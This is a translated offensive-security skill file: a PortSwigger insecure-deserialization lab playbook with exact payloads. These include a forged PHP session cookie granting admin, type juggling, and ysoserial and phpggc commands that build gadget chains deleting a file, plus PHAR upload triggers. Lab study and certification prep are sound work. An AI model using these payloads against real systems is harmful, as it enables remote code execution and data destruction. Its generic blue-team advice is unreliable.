---
name: Insecure Deserialization — Complete Deep Dive
title: 不安全的反序列化 —— 完整深度剖析
description: 完整的 PortSwigger 深度剖析，包含针对每种实验变体的精确 Payload，涵盖零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/insecure-deserialization/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 不安全的反序列化 —— 完整深度剖析

> **深度剖析实验手册** —— 覆盖每种 PortSwigger 实验变体，包含精确 Payload、
> 绕过技术与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实环境中的漏洞赏金狩猎
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 模糊测试过滤器、绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：修改序列化对象 🟢 学徒
```
Cookie: session=O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}
# 将 b:0 改为 b:1（admin=true）：
Cookie: session=Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjoxO30= (base64)
```
---

### 实验 2：修改数据类型 🟡 从业者
```
# 将密码字符串改为整数 0：
s:8:"password";s:6:"secret"  →  s:8:"password";i:0;
# PHP 松散比较：0 == "any_string" 为 TRUE
```
---

### 实验 3：利用应用功能 🟡 从业者
删除头像功能使用序列化对象中的文件路径。将路径改为 `/home/carlos/morale.txt` → 应用会删除目标文件。
---

### 实验 4：PHP 任意对象注入 🟡 从业者
寻找具有 `__destruct()` 或 `__wakeup()` 魔术方法的类。注入该类并控制其属性。
---

### 实验 5：Java 反序列化 Apache Commons 🟡 从业者
```bash
java -jar ysoserial.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64
```
用 ysoserial payload（base64 编码）替换会话 Cookie。
---

### 实验 6：PHP 预构建 gadget 链 🟡 从业者
```bash
./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64
```
使用泄露的 SECRET_KEY 签名，作为序列化 Cookie 注入。
---

### 实验 7：Ruby 已公开的 gadget 🟡 从业者
使用公开研究中已有的 Ruby 反序列化 gadget 链。
---

### 实验 8：自定义 Java gadget 链 🔴 专家
分析源代码，找到：可序列化类 → 危险方法调用链 → RCE。构建自定义链。
---

### 实验 9：自定义 PHP gadget 链 🔴 专家
顺着类自动加载链走：`__wakeup()` → `__toString()` → file_get_contents() → 任意文件读取。
---

### 实验 10：PHAR 反序列化 🔴 专家
```
# 上传伪装成图片的 PHAR 文件
# 通过以下方式触发：phar:///var/www/uploads/avatar.phar/test
# 任何对 phar:// 的文件操作（file_exists、fopen）都会触发反序列化
```


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建用于掩盖通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 搜索新的绕过方式
4. 与其他漏洞串联以提升权限
5. 尝试编码变体：URL、双重 URL、unicode、hex


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对漏洞类别的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础字符串匹配型 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过方式说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行清洗并严格类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger 实验](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/insecure-deserialization/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
